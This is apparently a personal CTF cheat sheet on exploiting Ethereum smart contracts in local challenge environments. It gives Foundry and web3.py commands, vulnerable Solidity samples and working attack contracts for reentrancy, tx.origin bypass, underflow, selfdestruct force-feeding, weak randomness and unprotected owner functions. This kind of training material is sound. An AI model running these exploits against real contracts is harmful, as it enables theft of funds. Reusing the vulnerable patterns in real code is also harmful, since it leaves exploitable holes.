# ⛓️ Hacking Blockchain

> Back to [[../00-INDEX/CTF-MASTER-INDEX|Master Index]]
> Related: [[../03-Crypto/Crypto-Master]] | [[../02-Web/Web-Master]]

---

## 🧠 Blockchain CTF Mindset

HTB blockchain challenges almost always involve **Ethereum smart contracts**. The goal is usually:
- Call `isSolved()` → returns `true`
- Drain a contract's ETH balance to 0
- Take ownership of a contract
- Bypass an access control check

You interact with a local Ethereum node (Ganache/Hardhat/Anvil) provided by the challenge.

**You don't need to know Solidity deeply — you need to know how to abuse it.**

---

## ⚡ Blockchain Quick Start

```bash
# Install tools
pip install web3
npm install -g ethers hardhat
curl -L https://foundry.paradigm.xyz | bash  # Foundry (cast, forge, anvil)
foundryup

# Connect to challenge node
# Challenge gives you:
# - RPC URL: http://TARGET:PORT
# - Private key (your funded wallet)
# - Contract address

# Check balance
cast balance WALLET_ADDRESS --rpc-url http://TARGET:PORT

# Call a function
cast call CONTRACT_ADDRESS "isSolved()(bool)" --rpc-url http://TARGET:PORT

# Send a transaction
cast send CONTRACT_ADDRESS "functionName()" --rpc-url http://TARGET:PORT --private-key PRIVATE_KEY
```

---

## Foundry / Cast Cheatsheet

```bash
# Read state (no gas)
cast call CONTRACT "functionName()(returnType)" --rpc-url RPC_URL
cast call CONTRACT "balanceOf(address)(uint256)" WALLET_ADDR --rpc-url RPC_URL

# Write state (costs gas, needs private key)
cast send CONTRACT "functionName()" --rpc-url RPC_URL --private-key PRIVKEY
cast send CONTRACT "transfer(address,uint256)" ADDR 1000 --rpc-url RPC_URL --private-key PRIVKEY

# Send ETH
cast send CONTRACT --value 1ether --rpc-url RPC_URL --private-key PRIVKEY

# Read storage slot (for hidden variables)
cast storage CONTRACT SLOT_NUMBER --rpc-url RPC_URL
# slot 0 = first variable, slot 1 = second, etc.

# Get contract bytecode
cast code CONTRACT --rpc-url RPC_URL

# Get transaction receipt
cast tx TX_HASH --rpc-url RPC_URL

# Convert values
cast to-wei 1 ether        # → 1000000000000000000
cast from-wei 1000000000000000000  # → 1.000000000000000000

# Decode calldata
cast 4byte-decode CALLDATA

# Compute function selector
cast sig "transfer(address,uint256)"  # → 0xa9059cbb

# Get ABI from etherscan (mainnet only)
cast interface CONTRACT_ADDRESS --chain mainnet
```

---

## Web3.py Quick Reference

```python
from web3 import Web3

# Connect
w3 = Web3(Web3.HTTPProvider('http://TARGET:PORT'))
print(w3.is_connected())

# Account setup
private_key = "0xYOUR_PRIVATE_KEY"
account = w3.eth.account.from_key(private_key)
wallet = account.address

# Load contract
abi = [...]  # Get from challenge files or decompile
contract = w3.eth.contract(address=CONTRACT_ADDRESS, abi=abi)

# Read (call)
result = contract.functions.isSolved().call()
owner = contract.functions.owner().call()
balance = w3.eth.get_balance(CONTRACT_ADDRESS)

# Write (transact)
tx = contract.functions.functionName(arg1, arg2).build_transaction({
    'from': wallet,
    'nonce': w3.eth.get_transaction_count(wallet),
    'gas': 200000,
    'gasPrice': w3.to_wei('1', 'gwei'),
})
signed = w3.eth.account.sign_transaction(tx, private_key)
tx_hash = w3.eth.send_raw_transaction(signed.rawTransaction)
receipt = w3.eth.wait_for_transaction_receipt(tx_hash)
print(receipt.status)  # 1 = success, 0 = revert

# Read raw storage
slot = w3.eth.get_storage_at(CONTRACT_ADDRESS, 0)  # Slot 0
print(slot.hex())

# Send ETH
tx = {
    'to': CONTRACT_ADDRESS,
    'value': w3.to_wei(1, 'ether'),
    'gas': 21000,
    'gasPrice': w3.to_wei('1', 'gwei'),
    'nonce': w3.eth.get_transaction_count(wallet),
}
signed = w3.eth.account.sign_transaction(tx, private_key)
w3.eth.send_raw_transaction(signed.rawTransaction)
```

---

## Vulnerability: Integer Overflow / Underflow

```solidity
// Solidity <0.8.0 — arithmetic wraps around
// uint overflow: type(uint).max + 1 = 0
// uint underflow: 0 - 1 = type(uint).max

// Vulnerable contract example:
mapping(address => uint) public balances;
function withdraw(uint amount) public {
    require(balances[msg.sender] - amount >= 0);  // ALWAYS TRUE for uint!
    balances[msg.sender] -= amount;
    payable(msg.sender).transfer(amount);
}
```

```python
# Exploit: withdraw more than you have
# balances[you] = 0
# withdraw(1) → 0 - 1 = 2^256 - 1 (MASSIVE underflow!)

contract.functions.withdraw(1).transact({'from': wallet})
print(contract.functions.balances(wallet).call())  # Now huge number
```

---

## Vulnerability: Reentrancy

```solidity
// Classic reentrancy — withdraw before balance updated
function withdraw() public {
    uint amount = balances[msg.sender];
    (bool success, ) = msg.sender.call{value: amount}("");  // ← re-enters here!
    require(success);
    balances[msg.sender] = 0;  // ← updated AFTER transfer
}
```

```solidity
// Attack contract
contract Attacker {
    VulnerableContract target;
    
    constructor(address _target) {
        target = VulnerableContract(_target);
    }
    
    function attack() external payable {
        target.deposit{value: msg.value}();
        target.withdraw();
    }
    
    receive() external payable {
        if (address(target).balance >= 1 ether) {
            target.withdraw();  // Re-enter!
        }
    }
}
```

```python
# Deploy attacker contract then call attack()
# Using cast:
# 1. Deploy Attacker.sol
forge create Attacker --constructor-args TARGET_ADDR --rpc-url RPC_URL --private-key PRIVKEY

# 2. Call attack with ETH
cast send ATTACKER_ADDR "attack()" --value 1ether --rpc-url RPC_URL --private-key PRIVKEY
```

---

## Vulnerability: tx.origin Authentication Bypass

```solidity
// Vulnerable: uses tx.origin instead of msg.sender
function withdraw() public {
    require(tx.origin == owner);  // VULNERABLE!
    payable(msg.sender).transfer(address(this).balance);
}
```

```solidity
// Attack: deploy an intermediary contract
// You (tx.origin) → AttackContract → Victim
// tx.origin = you (owner), msg.sender = AttackContract

contract PhishingAttack {
    VulnerableContract target;
    address owner;
    
    constructor(address _target) {
        target = VulnerableContract(_target);
        owner = msg.sender;
    }
    
    function attack() external {
        target.withdraw();
        payable(owner).transfer(address(this).balance);
    }
    
    receive() external payable {}
}
```

---

## Vulnerability: Selfdestruct / Force Feed ETH

```solidity
// Contracts that rely on address(this).balance for logic
// Can be bypassed by forcibly sending ETH via selfdestruct

contract ForceEther {
    constructor(address payable target) payable {
        selfdestruct(target);  // Sends ALL ETH to target, bypassing receive()
    }
}
```

```bash
# Deploy with ETH, target gets ETH even if it has no receive()
forge create ForceEther --constructor-args TARGET_ADDR \
  --value 1ether --rpc-url RPC_URL --private-key PRIVKEY
```

---

## Vulnerability: Weak Randomness

```solidity
// "Random" based on predictable values
function random() internal view returns (uint) {
    return uint(keccak256(abi.encodePacked(
        block.timestamp,    // ← Miner can manipulate
        block.difficulty,   // ← Known
        msg.sender          // ← Known
    )));
}
```

```python
# Predict the "random" number
from web3 import Web3
from eth_abi import encode

w3 = Web3(Web3.HTTPProvider(RPC_URL))
block = w3.eth.get_block('latest')

# Replicate keccak256(abi.encodePacked(timestamp, difficulty, sender))
packed = encode(['uint256', 'uint256', 'address'], 
                [block.timestamp, block.difficulty, wallet])
random_val = int(w3.keccak(packed).hex(), 16)
print(f"Predicted random: {random_val}")
```

---

## Vulnerability: Access Control (Missing / Broken)

```solidity
// No access control
function setOwner(address newOwner) public {  // Anyone can call!
    owner = newOwner;
}

// Initializer not protected
function initialize(address _owner) public {
    owner = _owner;  // Can be called again!
}
```

```bash
# Just call it
cast send CONTRACT "setOwner(address)" YOUR_WALLET --rpc-url RPC_URL --private-key PRIVKEY
cast send CONTRACT "initialize(address)" YOUR_WALLET --rpc-url RPC_URL --private-key PRIVKEY
```

---

## Reading Hidden Storage

```bash
# All Solidity storage is PUBLIC on-chain (even private variables!)
# Slot layout: variables declared in order, slot 0, 1, 2...

# Read slot 0 (usually owner or first variable)
cast storage CONTRACT_ADDR 0 --rpc-url RPC_URL

# For password stored in private variable at slot 1
cast storage CONTRACT_ADDR 1 --rpc-url RPC_URL

# Mappings: slot = keccak256(key . mapping_slot)
python3 -c "
from web3 import Web3
key = Web3.to_bytes(hexstr='0x' + '0' * 64)  # mapping key (padded)
slot = Web3.to_bytes(hexstr='0x' + '0' * 63 + '1')  # mapping at slot 1
print(Web3.keccak(key + slot).hex())
"
```

---

## CTF Blockchain Workflow

```
1. Read challenge description and Solidity source
2. Identify the win condition: isSolved(), owner == you, balance == 0
3. Scan for known vulnerabilities (see table below)
4. Check storage for hidden values: cast storage CONTRACT SLOT
5. Deploy attack contract if needed (via forge create)
6. Execute exploit
7. Verify: cast call CONTRACT "isSolved()(bool)"
```

---

## Common CTF Blockchain Patterns

| Pattern in Code | Vulnerability | Exploit |
|---|---|---|
| `tx.origin == owner` | tx.origin bypass | Phishing contract |
| `uint` arithmetic, Solidity <0.8 | Overflow/underflow | Arithmetic manipulation |
| `call{value:}` before state update | Reentrancy | Attack contract |
| `keccak256(block.timestamp...)` | Weak randomness | Predict on-chain |
| `address(this).balance == 0` | Force-feed ETH | selfdestruct |
| `private` password variable | Storage not private | cast storage |
| `initialize()` unprotected | Reinitialise | Call initialize yourself |
| `setOwner()` with no modifier | Missing access control | Call it directly |
| `delegatecall` to user-controlled addr | Arbitrary delegatecall | Malicious contract |

---

## Decompile Contract Bytecode (No Source)

```bash
# If source code not provided, decompile
# Online: https://app.dedaub.com/decompile
# Or: https://ethervm.io/decompile

# Get bytecode
cast code CONTRACT --rpc-url RPC_URL

# Heimdall (local decompiler)
cargo install heimdall-rs
heimdall decompile BYTECODE

# ABI from 4byte.directory
cast 4byte SELECTOR   # Look up function name from selector
```

---

## 🔗 Continue to...

- [[../03-Crypto/Crypto-Master]] — Ethereum uses keccak256, ECDSA
- [[../02-Web/Web-Master]] — Web frontend may wrap the contract
- [[../10-Methodology/CTF-Methodology]] — Workflow
